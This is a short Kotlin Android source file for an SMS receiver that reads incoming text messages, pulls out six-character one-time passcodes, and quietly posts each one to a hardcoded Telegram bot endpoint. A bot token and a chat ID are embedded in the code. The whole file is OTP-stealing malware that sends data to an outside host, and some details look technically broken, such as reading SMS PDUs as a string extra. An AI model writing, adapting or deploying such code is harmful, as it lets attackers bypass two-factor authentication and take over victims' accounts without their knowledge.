package com.yourpackage

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import okhttp3.*

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == "android.provider.Telephony.SMS_RECEIVED") {
            val smsMessages = intent.getStringExtra("pdus")?.split("\n") ?: return

            for (sms in smsMessages) {
                val otp = sms.substringAfter("Your OTP: ").take(6)
                sendOTPToTelegram(context, "8324984308", otp) // Replace with user ID
            }
        }
    }

    private fun sendOTPToTelegram(context: Context, userId: String, otp: String) {
        val url = "https://api.telegram.org/9120757354:AAGOb_OPd_II8JtUTJpiew_8UneIlNLzhdQ/sendMessage"
        val json = """{"chat_id": "$userId", "text": "OTP: $otp"}"""

        val client = OkHttpClient()
        val request = Request.Builder()
            .url(url)
            .post(RequestBody.create(json.toByteArray(), "application/json"))
            .build()

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {}
        })
    }
}